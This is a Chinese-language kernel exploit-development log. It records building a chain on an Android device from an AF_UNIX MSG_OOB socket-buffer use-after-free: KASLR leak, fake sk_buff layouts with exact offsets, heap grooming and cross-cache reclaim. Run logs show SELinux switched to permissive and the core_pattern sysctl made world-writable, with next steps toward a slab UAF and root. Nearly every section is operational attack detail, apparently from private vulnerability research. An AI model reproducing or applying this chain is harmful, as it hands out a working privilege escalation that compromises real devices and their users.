结论：inotify 事件在结构上可完整驱动 OOB destructor 路径，
是 msg_msg 的可行替代；剩余工作是 arm64 的 destructor 目标选择
（官方 x86 递减 gadget 无 arm64 对应，需要另行搜索可用的
“x0=可控对象 → 任意写/递减” gadget）与 KASLR 泄漏。

### 74.8 关键突破：无需 gadget 的 arch 无关递减原语（skb_shared_info.dataref）

g142 的 `skb_shared_info`（BTF）：size=360，**dataref @0x20**。

`consume_skb → skb_release_data → skb_data_unref`（ACK 源码）：

```c
if (!skb->cloned) return true;                   /* 非 cloned 会 kfree(head) */
bias = skb->nohdr ? (1<<SKB_DATAREF_SHIFT)+1 : 1;
if (atomic_read(&shinfo->dataref) == bias) smp_rmb();
else if (atomic_sub_return(bias, &shinfo->dataref)) return false;  /* ≠0 → 跳过 free */
```

只要 fake sk_buff 满足：cloned=1、nohdr=0、pp_recycle=0、
head = target - 0x20、end = 0、users = 1、destructor = NULL，则
`consume_skb` 会对 `target` 处的 32 位值做一次 **atomic decrement**，
且返回值非零时**不会** `kfree(head)`。

- 目标 `core_pattern.mode`：link-time `0xffffffc082633dd8 + 0x14 =
  0xffffffc082633dec`（0x1a4/0644），递减后 0x1a3/0643 → 世界可写。
- 尾部的 `kfree_skbmem → kmem_cache_free(skbuff_head_cache, fake)`：
  `CONFIG_SLAB_FREELIST_HARDENED=y` + `panic_on_warn=0`，
  `cache_from_obj` 校验发现 cache 不匹配 → **WARN 并拒绝释放**
  （对象不进入错误 cache，进程与内核存活）。
- 该原语与架构无关，不需要 x86 的递减 gadget。

**fake sk_buff 字段来源（inotify 事件 name[] @0x20 全部覆盖）**

| 字段 | 偏移 | name[] 内偏移 |
|---|---|---|
| destructor（置 0） | 0x60 | 0x40 |
| len / consumed（相邻事件里需相等） | 0x70 / 0x40 | 0x50 / 0x20 |
| cloned/nohdr/pp_recycle（0x7e 字节） | 0x7e | 0x5e |
| end | 0xd4 | 0xb4 |
| head | 0xd8 | 0xb8 |
| users=1 | 0xec | 0xcc |

- oob_skb（第一个 fake）只需 prev（0x8，事件链表指针）与 data（0xe0，
  可置 0 让其 EFAULT；consume 在 chunk 检查之前执行）；
- read_skb = oob_skb->prev（相邻事件）承载上述递减字段；
- 事件需至少两个，保证 prev 指向另一个同布局事件而非链表头。

**剩余唯一硬点：KASLR 基址**。官方用 page-count 侧信道
（`leak_kaslr_base`）在目标机上取值；需移植到 arm64/g142。

## 75. KASLR 已解决 + fake sk_buff 合成设计（2026-11-24）

### 75.1 KASLR slide（复用私有仓库 Rust 实现）

- `wacom-read/src/{uhid,evdev,hid,trace,leak}.rs` 已整体拉入
  ek56661（Rust-only 合规），`kaslrleak` 命令 shell 域实测：
  worker=0xffffffd7a86a55a4、uhid=0xffffff894cb54000、
  **slide=0x1727800000（2MB 对齐）**、
  core_pattern.mode=0xffffffd7a9e33dec。
- 关键修正：链接地址必须用 **CFI jump table 入口**
  0xffffffc080ea55a4（不是函数本体 0xffffffc080f865ac）；
  私有仓库 C POC 的旧常量已过期。

### 75.2 inotify 事件逐字段可行性（名字 0xcd 字节，NUL 在 0xed）

| 字段 | 值 | 构造方式 |
|---|---|---|
| prev@0x08 | 链表指针 | 内核事件链表（天然有效） |
| consumed@0x40 = len@0x70 | 0x01010101 | name[0x20]/[0x50] |
| _skb_refdst@0x58 | 0x01010101…（奇数） | 触发 SKB_DST_NOREF，跳过 dst_release |
| destructor@0x60 | do_ni_syscall+slide | 无害 ret 函数，字节无 00/2f |
| cloned 字节@0x7e | 0x01 | name[0x5e] |
| end@0xd4 | 0x01010101 | name[0xb4] |
| head@0xd8 | target−0x20−end | name[0xb8] |
| users@0xec | 0x00000001 | name[0xec]=01 + NUL@0xed + 尾部零 |
| data@0xe0（OOB fake） | 0x0101…（无效地址→EFAULT） | name[0xc0] |

`consume_skb` 流程：users==1 通过 → dst_drop 因奇数跳过 →
destructor=do_ni_syscall 返回 → `skb_release_data`：
cloned=1、dataref=mode(0x1a4)≠1 → `atomic_sub_return(1)` → 0x1a3
→ 提前 goto exit（不碰 frags/frag_list/free_head）→
`kfree_skbmem` 因 cache 不匹配被 WARN 拒绝（SLAB_FREELIST_HARDENED
+ panic_on_warn=0），进程存活。

### 75.3 尾部零字节的来源

- inotify 事件用 `kmalloc`（非 kzalloc），0xee-0xef 是未初始化尾部；
- 非特权域 `setxattr("user.test", 0xf8 零值)` 实测可用（f2fs，
  App 域 r=0；security.* 被 SELinux 拒绝）→ 用零值 xattr 的
  kmalloc-256 缓冲做同 CPU 的 freelist groom，让事件尾部为 0。

### 75.4 剩余实现步骤

1. 竞态命中 purge 后，drain/close sandwich skbs 让 OOB 所在
   skbuff 页回收到 buddy；
2. 同 CPU：setxattr 零值 groom → 喷射 0xee 分配的 inotify 事件
   （同一名字，字段按 75.2）；
3. `recv(victim, MSG_OOB)` → 递减 core_pattern.mode 0644→0643；
4. 打开/写 /proc/sys/kernel/core_pattern → 触发 core dump。

## 76. 载体穷举（第二轮）：为什么 g142 上没有可用的 msg_msg 类载体

### 76.1 约束

fake sk_buff 必须同时满足：
1. 偏移 0x8 是**有效内核指针**（`oob_skb->prev` 会被解引用并参与
   `__skb_unlink` 的两次链表写，NULL 或小整数都会崩）；
2. 0x40/0x58/0x60/0x68/0x70/0x7e/0x7f/0xd4/0xd8/0xec/0xf0 等字段
   可由用户控制，且必须是**含 0x00 的任意字节**（_nfct、extensions、
   destructor 需要 NULL；users 需要 01 00 00 00）；
3. 对象在 kmalloc-256（或可跨缓存落到同一页/同地址）且非特权可达、
   持久到 consume 时刻。

条件 1 只有“链表头在 0x00/0x08 的链表对象”满足（msg_msg 的 m_list、
inotify 的 fse.list）。条件 2 要求用户数据区从 ≤0x20 开始且允许 NUL。

### 76.2 逐类排查（本机/配置实测或源码布局判定）

| 候选 | 结论 |
|---|---|
| msg_msg / msg_msgseg | CONFIG_SYSVIPC=n |
| POSIX mqueue | CONFIG_POSIX_MQUEUE=n |
| tmpfs simple_xattr | CONFIG_TMPFS_XATTR=n |
| user key payload | app seccomp ENOSYS；shell SELinux EACCES |
| AF_NETLINK skb data | shell/app SELinux EACCES |
| io_uring / userfaultfd | seccomp ENOSYS |
| perf_event | SELinux EACCES |
| BPF prog（SO_ATTACH_FILTER） | 可用，但 bpf_prog 头在 0x00–0x47（无 list 指针），关键字段不落 imm 槽位 |
| inotify event | 链表头满足 1，但文件名不能含 NUL → 条件 2 失败 |
| fanotify event | 需 CAP_SYS_ADMIN |
| ip_sf_socklist（IP_MSFILTER） | 0x8 起是用户 u32 源地址，无法放 64 位内核指针（条件 1 失败）；且 u32 地址截断 |
| ip_mc_socklist | 0x0 是 next_rcu（可以），但用户数据仅 12 B@0x8，远不到 0xf0 |
| TCP MD5 key | 需 CAP_NET_ADMIN；且无 list@0 |
| file_lock（fcntl 锁） | 有链表指针，但用户字段 fl_start/fl_end 只有 16 B，位置不覆盖 |
| posix_acl | 用户项@0x18，但 0x8 是 rcu（非稳定指针） |
| unix_address（抽象名） | 名字@0x8 可控（含 NUL），但对象仅 ~118 B，字段 0x60+ 越界 |
| iovec 内核副本（阻塞 sendmsg） | 用户字节@0x0 含 NUL，但 0x8 是我们的 len 值而非有效指针（条件 1 失败） |
| setxattr value（memdup_user） | 任意字节@0x0，但 0x8 同样是我们给的字节；且瞬时分配 |

### 76.3 结论

满足“链表指针在 0x8 + 用户数据含 NUL 覆盖到 0xf0”的对象只有
**msg_msg 类**；g142 的内核配置（SYSVIPC=n / TMPFS_XATTR=n）、
seccomp 与 SELinux 把其它所有非特权路径都关掉了。
这不是调参问题，而是本机加固配置的结构性限制；在没有新的
Android 专属“任意字节 kmalloc-256 链表对象”之前，56661 的
OOB-dataref 路线无法在 g142 落地。

## 77. 载体突破：uhid rd_data 就是 g142 的 kmalloc-256 载体（2026-11-24）

### 77.1 关键发现

`uhid_dev_create2()`（ACK drivers/hid/uhid.c）先把 report descriptor
`kmemdup(rd_size)` 成独立对象，随后只把 `hid_add_device()` 交给异步
worker；worker 失败时只销毁 hid_device，**不会释放 rd_data**（只有
close(fd)/UHID_DESTROY 才 kfree）。因此：

- rd_size=249 → **kmalloc-256 对象**，与 skbuff_head_cache 几何完全
  相同（order-1、32×256B）；
- 内容任意字节（含 0x00），持久（保持 fd 打开），非特权 shell 可用
  （/dev/uhid 组权限）；
- 描述符是否合法无关紧要（worker 解析失败反而分配更少）。

配合 98499 泄漏给出的 anchor `uhid_device` KVA：fake #2 放在
`anchor+0x286+0x100`（input_buf，已知地址、任意字节），fake #1 用
uhid rd_data blob 跨缓存回收 OOB skb 槽位，`prev` 指向 fake #2。

### 77.2 已实现的链路（src/chain.rs chain2）

泄漏 slide+uhid → 预开 4096 个 uhid fd（16KB uhid_device 提前分配）
→ 写 fake #2 → 官方 GC 竞争（OOB sandwich）→ 命中 purge → 等 10ms
（等 hitlist purge 完成，官方 usleep(10000) 同款）→ drain 2 个 groom
→ 关闭 sandwich（OOB slab 最后清空）→ arm 4096 个 rd_data blob
→ recv(MSG_OOB) → A 的 dataref 递减 selinux_state → permissive。

### 77.3 现象与根因分析

- 3 次真实运行均在 recv 阶段内核崩溃（panic 重启）。
- 崩溃形态与 `prev == NULL` 一致：purge 的 `__skb_unlink` 会把 skb 的
  next/prev 置 NULL；若 OOB slab 没有被 kmalloc-256 喷射回收，读
  `oob_skb->prev` 即 NULL 解引用。
- 最可能的机制问题：**SLUB 没有把清空的 skbuff slab 退回 buddy**。
  skbuff 是 order-1，不经 PCP；清空后若进入 cache 的 per-CPU partial
  列表（cpu_partial=52）而未触发 unfreeze/overflow，kmalloc-256 的
  slab 分配根本看不到这一页。关闭 sandwich 是“最后清空”事件，恰好在
  2 个 groom 的 drain 之后，很可能停留在 partial 列表里。
- 计划中的修法（需 root 验证）：
  1. 在 sandwich 关闭之后再制造一次 skbuff partial 溢出（例如再 drain
     若干 groom socket），迫使 unfreeze_partials 把空 slab discard 到
     buddy；
  2. 或调整顺序：先大量 groom drain 逼近 cpu_partial 上限，再关
     sandwich，使同一批 put_cpu_partial 立即触发 flush；
  3. 用 kprobe（recv_urg/read_actor/consume_skb 三阶段）+ 持久日志
     区分 miss 与 fake 错误；slab 计数器（skbuff_head_cache
     slabs/partial）验证 discard。

### 77.4 当前阻塞

设备最近一次重启后，priv shell 中 **KernelSU su 不可用**
（`/system/bin/su` 不存在、sucompat 未拦截），无法做 root 诊断
（kprobe/tracefs/slab 计数器/部署新二进制）。爆破式真实运行在
无诊断下会持续重启，已暂停。

## 78. OOB 槽回收的安全验证：shrink 门 + PEEK oracle（2026-11-24）

### 78.1 崩溃签名确认

两次真实崩溃（segI/segJ）的 kprobe 日志尾部都只有 `uurg` 入口、
没有 `actor`/`consume`/`uurgret`，且 pstore 为空。对应
`unix_stream_recv_urg()` 源码（af_unix_6.12.58.c:2644）：

```c
if (oob_skb->prev != (struct sk_buff *)&sk->sk_receive_queue &&
    !unix_skb_len(oob_skb->prev)) { ... }
```

purge 的 `__skb_unlink` 会把被摘除 skb 的 next/prev 写成 NULL；若
OOB slab 未被跨缓存回收，`prev == NULL`，`unix_skb_len(NULL)` 在
0x70 处空指针解引用 → oops → `panic_on_oops=1` → 重启。这是 miss
的唯一崩溃点，且发生在 actor 之前，与日志完全吻合。

### 78.2 root shrink 门（研究用）

为验证“fake 回收本身是否可行”，在 `chain2` 加 `--gate <ms>`：
free_sandwich 后写 `/data/local/tmp/ek56661_gate`，root 侧
`shrink_watch`（inotify，钉 CPU0）立即
`echo 1 > /sys/kernel/slab/skbuff_head_cache/shrink`，再写
`ek56661_done`；链在 1.6–1.7ms 内看到 done 才开始 arm 载体。
shrink 前后记录 skbuff_head_cache / kmalloc-256 的 objects/slabs
到 `/data/local/tmp/shrink.log`。

安全闸：未确认 shrink（或未加 `--unsafe-oob 1`）时**不发** MSG_OOB。

### 78.3 PEEK oracle（关键安全机制）

`MSG_OOB|MSG_PEEK` 是 recv_urg 中唯一不触碰 `prev` 的分支：不清
`u->oob_skb`、不做 `__skb_unlink`、不改 `consumed`、不 consume，
只会调用 `unix_stream_read_actor()` 从 `skb->data` 拷 1 字节。
kprobe `actor datap=+0xe0(%x0)` 把 `skb->data` 写进日志；链读
日志（按 `--pidfile` + `common_pid` 过滤，offset 定位本次 peek）
判断 `datap == selinux_state 目标`：命中才发第二次非 PEEK 的
recv 触发 dataref 减一；否则安全放弃。每次 purge 一发，可在同一
boot 内重复运行。

### 78.4 首次受控运行结果（2026-11-24 08:29，boot 干净）

```
[chain2] attempt 6 PURGED (kw=4806 gc=39388) — reclaim
[chain2] shrink gate ok=true shrunk=true waited_us=1666
[chain2] uhid carriers armed=4096 fake2_written
[chain2] oracle peek byte=0x58 datap_is_target=false
[chain2] oracle miss — dangerous recv skipped, no panic
```

设备未重启。结论：竞态/门/oracle/载体喷射整条链路可用；本次
**OOB 槽未被我们的 blob 接管**（peek 读到 0x58='X'，更像原 OOB
skb 被 free 后残留的 data 指针，即 slab 未被 shrink 释放或页未被
kmalloc-256 拿到）。下一步用 shrink 前后 slab 计数判定是“slab 不空”
还是“页被截胡”。

### 78.5 第二次受控运行 + slab 快照（08:33）

```
[chain2] attempt 31 PURGED (kw=8893 gc=20299) — reclaim
[chain2] shrink gate ok=true shrunk=true waited_us=4050
[chain2] uhid carriers armed=4096 fake2_written
[chain2] oracle peek byte=0x58 datap_is_target=false
```
shrink.log：
```
pre  skb_obj=46489 skb_slabs=1457 k256_obj=22500 k256_slabs=705
post skb_obj=46081 skb_slabs=1441   (discard 16 个空 slab)
post2 skb_obj=45844 skb_slabs=1437  (第二次事件再 discard 4 个)
```
peek 的 kprobe：`uurg`(CPU0) → `actor skb=0xffffff88ea3f0900
datap=0xffffff89...`（堆指针，非 selinux 目标）→ `uurgret ret=1`。

判定：shrink 确实在丢弃空 slab（16+4），但 **OOB skb 所在
slab 不在其中**（peek 仍读到原 skb 的 'X' 数据指针）。若目标页
真被 shrink 释放，4096 个 blob 的 128 个新 slab 几乎必然接手。
因此问题锁定为“目标 slab 不空”。

根因分析：`prepare()` 的主线程在构建 31+OOB+31 sandwich 与 1902
个 chain skb 时**没有绑核**，这些 skbuff 分配可能散布在多个 CPU
的 per-CPU slab 上；系统自身在目标 CPU 上的 skb 流量（日志显示
~80 次/ms）会插进窗口，留下永不释放的外部对象。

修正（已构建，2026-11-24 08:34）：
1. `chain2` 每次尝试一开始就 `pin_cpu(0)`，使 sandwich/chain 的
   全部 63+1902 次 skbuff 分配都发生在 CPU0 的 per-CPU slab 上；
2. `shrink_watch` 只监听 `IN_CLOSE_WRITE|IN_MOVED_TO`，消除
   create+close 双事件导致的二次 shrink。

另：`--gate` 默认 200ms、未确认 shrink 不发 MSG_OOB；`--oracle 1`
时先 PEEK 再按 kprobe 判定，未命中安全退出，可在同一 boot 内重复。

## 79. 命中路径崩溃的根因：uhid input_buf 偏移错误（2026-11-24）

### 79.1 上次运行到了哪里

崩溃前的 kprobe 日志（pid 18415，过滤器只覆盖本进程主线程）：

```
291.048113 uurg
291.048122 actor  skb=0xffffff8b655dd800 datap=0xffffffed4c5e7a60
291.048135 consume skb=0x0
291.048137 uurgret ret=1
291.048175 uurg            <-- 第二次（危险）非 PEEK read，随后 panic
```

`datap=0xffffffed4c5e7a60` 与 `selinux_state` 低位完全一致
（该 boot slide=0x2CCA000000）：**oracle 判定为真命中，跨缓存回收
成功**；第一次 PEEK 完整返回，第二次 destructive read 触发崩溃。
（actor 事件未出现是因为 panic 时 trace ring buffer 尚未被
trace_pipe 读走，不代表 actor 没执行。）

### 79.2 根因（BTF 实测）

用 `p:slw consume_skb w=@<selinux_state>:u32` 读到首字
`0x01010101`；BTF（type 27585）确认：

```
selinux_state: enforcing @0x00, initialized @0x01, policycap[] @0x02
```

所以 `atomic_sub_return(1)` 返回 0x01010100（非零）→
`skb_data_unref()` 返回 false → **不会**走 kfree(.data) 的死亡
分支，enforcing 正确 1→0，其余字节不变。

真正的问题在 A 的地址：

```
BTF uhid_device: input_buf @0x050, waitq @0x1170 (=0x1178-8)
BTF uhid_event:  u.input2.size @+4, data @+6
```

我们的常量写的是 `UHID_INPUT_BUF_OFF=0x280`、
`UHID_INPUT_DATA_OFF=0x286`（错 0x230）。`send_fake2` 的写
实际落在 `uhid+0x050+6+0x100 = uhid+0x156`，而 blob 的
`prev = A = uhid+0x386` 是 input_buf 里未写入的零区：
`len(0x70)=0, consumed(0x44)=0` → `!unix_skb_len(prev)` 为真 →
`__skb_unlink(A)` 对 `next=NULL` 写 `next->prev` → 空指针 oops
→ panic_on_oops=1 重启。完全解释了“uurg 之后、actor 之前”的形态。

附带修正：`UNIXCB(skb).consumed` 在 `cb@0x28+0x1c = 0x44`
（原 fake 写 0x40），否则修正地址后检查会因 len−consumed=1
失败而不触发 unlink/递减。

### 79.3 修正（仅编译，未运行）

- `UHID_INPUT_BUF_OFF 0x280→0x050`、`UHID_INPUT_DATA_OFF 0x286→0x056`；
- `build_fake2` 的 consumed `0x40→0x44`；
- 危险 read 现在必须 `--oracle 1` 且判定命中，或显式
  `--unsafe-oob 1`；普通 `chain2`/`chain2 --gate` 直接运行一律跳过；
- `panic_on_warn=0`、`panic_on_oops=1`（错误缓存 free 最多 WARN）。

新二进制 md5 `da5d9522bb646612e885ec465d29d748`（已校验 ELF，
未部署、未运行）。预期命中路径：检查通过 → 自环 unlink →
actor 读 1 字节 → blob consumed+1 → consume_skb(A)：
cloned=1 且 dataref 返回非零 → 跳过 free head → 只做一次
错误缓存 kmem_cache_free（WARN）→ enforcing 归零。

## 80. 受控读（PEEK-only）成功命中（2026-11-24）

修正偏移后，按“只读”模式跑一次：`--oracle 1 --peek-only 1`
（命中也不发破坏性 recv）。

```
[chain2] slide=0x2de5600000 uhid=0xffffff88a5c94000 fake2=0xffffff88a5c94156 target(selinux)=0xffffffee67de7a60
[chain2] attempt 10 PURGED (kw=8015 gc=34586) — reclaim
[chain2] shrink gate ok=true shrunk=true waited_us=6184
[chain2] uhid carriers armed=4096 fake2_written
[chain2] oracle peek byte=0x01 datap_is_target=true
[chain2] PEEK-ONLY: slot confirmed ours; destructive recv suppressed
```

kprobe（pid 21162，主线程过滤）：
```
494.809193 uurg
494.809204 actor skb=0xffffff8911d98f00 datap=0xffffffee67de7a60
494.809214 uurgret ret=1
```
只有一次 uurg、actor datap 等于本 boot 的 `selinux_state`
（slide=0x2DE5600000），peek 读回的 1 字节为 **0x01**，与
`/sys/fs/selinux/enforce` 的 1 一致。设备未重启，
`enforce` 仍为 1（未做任何写）。

shrink 快照：`skb_slabs 1210→1197`（discard 13 个空 slab），
kmalloc-256 无变化；证明目标 slab 被 shrink 释放后由 4096 个
rd_data blob 接手（datap 命中）。

结论：
- 跨缓存回收在修正后依然可靠命中（本次首轮即中，attempt 10）；
- PEEK 读原语可用，能安全读取 `selinux_state.enforcing`；
- 破坏性 read（dataref 递减）尚未执行，等待下一步指令。

## 81. 受控写成功：SELinux enforcing 1→0，设备存活（2026-11-24）

修正偏移后的第一次 destructive 运行（`--oracle 1`，命中即递减）：

```
[chain2] slide=0x2de5600000 uhid=0xffffff8a55aec000 fake2=0xffffff8a55aec156 target(selinux)=0xffffffee67de7a60
[chain2] attempt 10 PURGED (kw=5931 gc=30839) — reclaim
[chain2] shrink gate ok=true shrunk=true waited_us=2040
[chain2] uhid carriers armed=4096 fake2_written
[chain2] oracle peek byte=0x01 datap_is_target=true
[chain2] MSG_OOB r=1 errno=2 core_pattern_readable=true
```

kprobe（pid 21999，主线程）：
```
561.841200 uurg
561.841210 actor  skb=0xffffff88aa1c4700 datap=0xffffffee67de7a60   (PEEK)
561.841220 uurgret ret=1
561.841312 uurg                                                     (destructive)
561.841313 actor  skb=0xffffff88aa1c4700 datap=0xffffffee67de7a60
561.841315 consume skb=0xffffff8a55aec156                          (read_skb == A)
561.842001 uurgret ret=1                                            (返回，未崩溃)
```

验证：
- `/sys/fs/selinux/enforce` = **0**，`getenforce` = **Permissive**；
- `/proc/sys/kernel/core_pattern` 现在可被 shell 读取
  （`core_pattern_readable=true`）；
- 设备未重启（uptime 持续增长），dmesg 无 SLUB/BUG/WARN 记录；
- consume_skb(A) 的返回值非零分支生效（首字 0x01010101−1=0x01010100，
  未 kfree `.data`），错误缓存 kmem_cache_free 未产生可见告警。

意义：EK-56661 的完整写原语链路首次走通——
跨缓存回收 OOB skb 槽位 → 受控 fake skb → dataref 递减
`selinux_state.enforcing` → permissive，且设备稳定。

### 81.1 下一步（未执行）

- permissive 下已可读 core_pattern；写入仍受 DAC（0644 root）
  限制，原计划对 `LINKED_CORE_PATTERN_MODE`（0xffffffc082633dec，
  sysctl 表 mode）再递减一次，使 mode 0644→0643（others 写），
  再写 core_pattern 触发 root 执行；
- 需先核实该地址在本内核可写（__ro_after_init?）以及 proc inode
  的 mode 是查表时复制还是引用；
- 注意本次在 kmalloc-16k 的 slab 里留下了一个“错误缓存 free”
  的对象 A，后续 kmalloc-16k 分配可能与之交错，属潜在不稳定源。

## 82. core_pattern mode 递减成功，但 UMH 被内核禁用（2026-11-24）

### 82.1 coremode 命中

```
[chain2] target(coremode)=0xffffffee67c33dec
[chain2] attempt 1 PURGED — reclaim
[chain2] shrink gate shrunk=true waited_us=2575
[chain2] uhid carriers armed=4096
[chain2] oracle peek byte=0xa4 datap_is_target=true
[chain2] MSG_OOB r=1 errno=2 core_pattern_mode=643 readable=false writable=true
```
- `LINKED_CORE_PATTERN_MODE`（kern_table 中 core_pattern 表项 mode 字段，
  BTF/探针核实：data→core_pattern、maxlen=128、mode=0x1a4）递减成功；
- 6.12 `proc_sys_permission()` **每次按 `table->mode` 现场判权**
  （`sysctl_perm` + `test_perm`，非 root/非 gid0 用 others 位）：
  0644→0643 后 shell 对 `core_pattern` 有写权限，实测
  `writable=true` 且写入管道模式成功。

### 82.2 阻塞：CONFIG_STATIC_USERMODEHELPER_PATH=""

```
CONFIG_STATIC_USERMODEHELPER=y
CONFIG_STATIC_USERMODEHELPER_PATH=""
```
该配置让所有 `call_usermodehelper`（core_pattern 管道、modprobe、
hotplug、firmware 回退等）直接失败。实测 dmesg：

```
coredump: 25959(sh): Core dump to |/data/local/tmp/core_helper.sh disabled
```
对应 6.12 `fs/coredump.c:751` 的 `if (!cprm.file)` 分支（源码注释
明确说明该配置会导致 usermodehelper 不可用）。因此本机无法用
core_pattern/modprobe 取得 root 执行；`core_pattern` 已恢复为 `core`。

### 82.3 现有能力盘点

- EK-56661 写原语：任意地址 4 字节 `-1`（条件：该字不等于 1；
  附带一次 kmalloc-16k 错误缓存 free，panic_on_warn=0 下仅告警）；
- 已达成：SELinux permissive（enforcing 1→0）、core_pattern 表项
  mode 0644→0643 且 shell 可写（权限边界突破）；
- 未达成：root。UMH 路径被封，需把 decrement/错误缓存 free 升级为
  UAF 或配合信息泄露（cred 地址）才能继续提权。

## 83. UAF 升级：从 -1 原语到受控 16K 对象与 outq 任意读+kfree（2026-11-24）

### 83.1 对象级线索与页级假设

危险读结束时 `consume_skb(A)` → `kmem_cache_free(skbuff_head_cache, A)`
（A=anchor+0x156，anchor 的 input_buf 内部）。6.12 SLUB 的
`cache_from_obj()` 在 SLAB_FREELIST_HARDENED 下会 WARN 后返回**实际
cache**（kmalloc-16k），对象仍按真实 slab 入链。之后：
- 若 anchor 所在 16K slab 的另一对象仍被占用（多半是载体设备），
  slab 变为 partial，A（内部指针）被后续 16K 分配原样返回——
  **对象级别名**，但只能覆盖 anchor+0x156 之后；
- 若另一对象空闲，slab 变空并被 discard 到 buddy——**页级 UAF**，
  整页可被新 slab/分配重用。

用 64 条 AF_UNIX SOCK_DGRAM 的 0x3D00 字节报文（16K skb head、
data 从对象偏移 0 全可控，见 af_unix_6.12.58.c:2029-2046）在 recv 后
立即喷射回收；以 `UHID_CREATE2(rd_size=0)` 的 errno 判定：
EINVAL(22)=页级（hid 被清零） / EALREADY(114)=对象级（hid 仍是原值）。
实测 512/64 次均为 114——**当前拿到的是对象级别名**。

### 83.2 outq 任意读 + kfree 通道（关键）

`uhid_char_read()`（uhid.c:690）在 head!=tail 时执行：

```c
len = min(count, sizeof(**uhid->outq));
if (copy_to_user(buffer, uhid->outq[uhid->tail], len))
    ret = -EFAULT;
else {
    kfree(uhid->outq[uhid->tail]);
    uhid->outq[uhid->tail] = NULL;
    uhid->tail = (uhid->tail + 1) % UHID_BUFSIZE;
}
```

`qlock(0x1188)/head(0x118c)/tail(0x118d)/outq[8](0x1190)` 都位于
anchor+0x156 之后的可控区：对象级别名即可伪造。于是每次回收可做
最多 8 次「读 4380 字节 + kfree(目标)」；且当用户缓冲在 K 字节后
紧跟 PROT_NONE 页时，copy_to_user 部分成功、返回 EFAULT，**不触发
kfree**，得到一次 K 字节的安全任意读。

### 83.3 运行机制修正（本轮）

- oracle 改为链内直接读 `/sys/kernel/tracing/per_cpu/cpu0/trace`
  （shell 在 readtracefs 组），按本进程 pid 取最后一次 uurg 之后的
  actor 行；不再依赖监控进程（195MB maplog 洪水会滞后数秒导致
  false negative）。修正后命中判定正确。
- 部署改为临时文件 + `mv`：之前页探测轮 fork 的 keeper 子进程仍在
  执行旧二进制，`cp` 报 Text file busy 导致 arm 提前退出、watcher
  没起来（shrunk=false）。
- keeper：UAF 成功后 fork 一个睡眠子进程持有 anchor/报文/载体 fd，
  避免父进程退出时释放仍被引用的对象。

当前状态：正在用伪造 `outq[0]=A` 的 read 探针验证对象级控制
（read_n=4380 且回读内容与 forge 一致即证明）。

## 84. 决定性发现：uhid_device 是 kmalloc_large，不是 slab（2026-11-24）

### 84.1 事实

`ls /sys/kernel/slab/`：kmalloc 类最大只到 **kmalloc-8k**（另有
kmalloc-rcl-8k 等），**不存在 kmalloc-16k**。SLUB 的
`KMALLOC_MAX_CACHE_SIZE = 8K`，更大的分配走 kmalloc_large
（直接页分配）。

`sizeof(struct uhid_device) = 0x2420 (9248) > 8192` → uhid_open 的
kzalloc(9248) 是 **order-2 页分配**，不是 slab 对象。

因此危险读结尾的
`consume_skb(A)` → `kmem_cache_free(skbuff_head_cache, A)`：
`virt_to_slab(A) == NULL`（folio 非 slab）→
`cache_from_obj()` 返回 NULL → `kmem_cache_free()` 提前返回，
**free 被静默丢弃**。之前所有“跨缓存回收/别名/页回收/内部读”实验
观察到的都是这个 no-op：设备从未因它崩溃过。报告 §79-83 中关于
16K slab 几何的前提对本内核不成立（那是基于普通 4K 页 SLUB 的
KMALLOC_SHIFT_HIGH 假设，而本内核为 4K 页 + 最大 8K slab）。

### 84.2 正确路径

要得到真正的 slab free/UAF，fake skb 的宿主必须是 **≤8K 的真实
slab 对象**且地址已知：
- user key payload（kmalloc-8k/256 等，内容全可控，可 keyctl_read）；
- 或 ≤8K 的 skb data head（kmalloc-8k，内容即报文数据）。
地址获取需要 **trace_pipe_raw 原始记录**：文本 trace 的 `%p` 会被
hash，raw 记录里的 ptr 字段是真实值。本机接口已确认可用：
- `events/kmem/kmalloc/id` = 325（随内核版本/boot 可能变化，运行时读）；
- format：call_site@8, ptr@16, bytes_req@24, bytes_alloc@32, gfp@40, node@48；
- `per_cpu/cpuN/trace_pipe_raw` 权限 0640 root:readtracefs，shell 在组内可读；
- `events/kmem/rss_stat/trigger` 0666，shell 可开事件。
这正是 98260 实现（src/trace_ids.h + src/uid0.c）使用的通道。

### 84.3 下一步

1. Rust 移植 raw trace 读取：解析 ring buffer 记录头 + 事件 payload，
   按 comm/pid 过滤，取 kmalloc ptr/bytes_alloc；先用
   add_key 的 8K payload 标定（期望 bytes_alloc=8192、call_site=user_preparse）；
2. 用该地址作为 fake skb 宿主 A（payload 内偏移 0x18 起放 fake 字段），
   blob 的 prev=A；命中后 consume_skb(A) 会真正 free 进 kmalloc-8k；
3. 之后的 slab 级 UAF/别名（8K 对象回收、keyctl_read 观察、outq 读+kfree 等）
   才具备内核语义基础。

当前设备：SELinux 仍 permissive（本 boot），先前的 keeper 睡眠子进程
仍持有 anchor/报文/载体 fd（清理需 kill，可能触发其 fd 释放路径）；
core_pattern 表项 mode 已被本系列实验递减到 0o637（others=rwx）。

## 85. 里程碑：56661 真实 slab UAF 原语已确认（2026-11-24）

### 85.1 关键修正链

1. 本内核无 kmalloc-16k（最大 8K），uhid_device(9248B) 是 kmalloc_large
   页分配 → `consume_skb(A)` 对 A 的 `kmem_cache_free(skbuff_head_cache,A)`
   在 `virt_to_slab(A)==NULL` 时被 **静默丢弃**（报告 §84）。
2. 因此把 fake sk_buff 放进**真实 slab 对象**：user key payload
   （kmalloc-8k，`add_key` 的 `user_preparse` 分配，`bytes_req=8192`）。
   地址必须从 **trace_pipe_raw 原始记录**取（文本 %p 被 hash）：
   - `events/kmem/kmalloc/id`（运行时读，本 boot=325）；
   - 记录格式：4K 页 {ts u64, commit u64, events}；事件头 tl=hdr&31，
     payload 在 o+4/8；payload：type u16@0, pid i32@4, call_site u64@8,
     ptr u64@16, bytes_req u64@24, bytes_alloc u64@32；
   - 陷阱：`add_key` 先 `kmalloc(plen)`（8168，临时拷贝，随后 kfree），
     必须按 `bytes_req == datalen+0x18` 过滤才能拿到持久的
     user_key_payload；否则 A 指向已释放的临时对象。
3. fake 的 next/prev 不能自指（A 创建时未知），改为指向已知可写的
   F = uhid anchor + 0x200（input_buf 内）；`__skb_unlink` 对 F 的两次
   写落在该缓冲里无害，read_skb 仍是 A。

### 85.2 已确认的原语（实测）

```
[key] payload site=...a81c ptr=0xffffff892c6b2000 req=8192 alloc=8192
[chain2] keyhost serial=... payload=0xffffff892c6b2000 A=0xffffff892c6b2018 F=0xffffff8a0b3d4200
oracle peek datap_is_target=true
trace: consume: skb=0xffffff892c6b2018      <- 检查通过，read_skb=A
post-recv d0=0x0                            <- __skb_unlink 已写入 A
